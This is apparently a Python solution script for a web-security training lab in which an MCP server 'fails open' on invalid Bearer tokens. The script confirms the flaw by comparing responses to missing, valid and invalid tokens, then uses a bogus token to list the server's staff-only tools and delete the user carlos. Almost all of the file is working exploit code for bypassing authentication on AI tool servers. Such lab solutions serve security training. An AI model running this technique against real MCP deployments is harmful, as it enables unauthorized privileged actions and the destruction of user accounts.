"""
LAB — MCP server authentication fails open

Goal: delete the user carlos by exploiting fail-open handling of unrecognized tokens.

Vulnerability: when the server receives an invalid Bearer token, instead of
rejecting the request it falls back to a default staff identity, exposing
restricted tools (list_users, delete_user).
"""

import argparse
import json
import re
import requests
from mcp_common_functions import lab_status, parse_mcp, rpc_initialize, rpc_tools_call, rpc_tools_list, tool_text, web_login

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, base, body, auth=None):
    """Send a JSON-RPC request to the /mcp endpoint with an optional Bearer token."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)

def read_api_key(session, base):
    """Extract the API key from the authenticated user's /my-account page."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key not found on /my-account (login failed?)")
    return m.group(1)

def find_tool(tools, keywords, required_params=None):
    """Select the best matching tool from tools/list by keywords and required parameters."""
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"No tool found for keywords={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Multiple candidates ({best}), selected '{best[0]}'")
    return best[0]


INVALID_TOKEN = "invalidtoken123"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 4 - auth fails open")
    ap.add_argument("url", help="Lab base URL")
    ap.add_argument("--user", default="wiener", help="web username (default: wiener)")
    ap.add_argument("--password", default="peter", help="web password (default: peter)")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Step 1: web authentication and retrieval of the reference API key.
    web_login(s, base, args.user, args.password)
    valid_key = read_api_key(s, base)
    print(f"[*] User '{args.user}', valid API key: {valid_key}")

    # Step 2: verify fail-open behavior by comparing three auth states.
    r_none, _ = mcp(s, base, rpc_initialize(), auth=None)
    r_valid, _ = mcp(s, base, rpc_initialize(), auth=valid_key)
    r_inval, _ = mcp(s, base, rpc_initialize(), auth=INVALID_TOKEN)
    print("[*] Bearer token test on initialize:")
    print(f"    no token      -> HTTP {r_none.status_code}")
    print(f"    valid token   -> HTTP {r_valid.status_code}")
    print(f"    invalid token -> HTTP {r_inval.status_code}")

    if r_inval.status_code != 200:
        print("[!] Invalid token rejected: fail-open not confirmed.")
        return

    # Step 3: enumerate tools exposed with the invalid token.
    _, tools_resp = mcp(s, base, rpc_tools_list(), auth=INVALID_TOKEN)
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    print(f"[+] Fail-open confirmed, visible tools: {names}")

    list_tool = None
    try:
        list_tool = find_tool(tools, ["list", "user"])
    except RuntimeError:
        pass
    delete_tool = find_tool(
        tools, ["delete", "remove", "user"], required_params=["username"]
    )
    print(f"    staff tools found: list='{list_tool}', delete='{delete_tool}'")

    # Step 4: delete the target user via the restricted tool.
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        auth=INVALID_TOKEN,
    )
    print(f"[*] {delete_tool}('carlos') -> {tool_text(res)}")

    status = lab_status(s, base)
    if status == "solved":
        print("[+] carlos deleted -> LAB 4 SOLVED")
    else:
        print(f"[!] Lab status: {status}")


if __name__ == "__main__":
    main()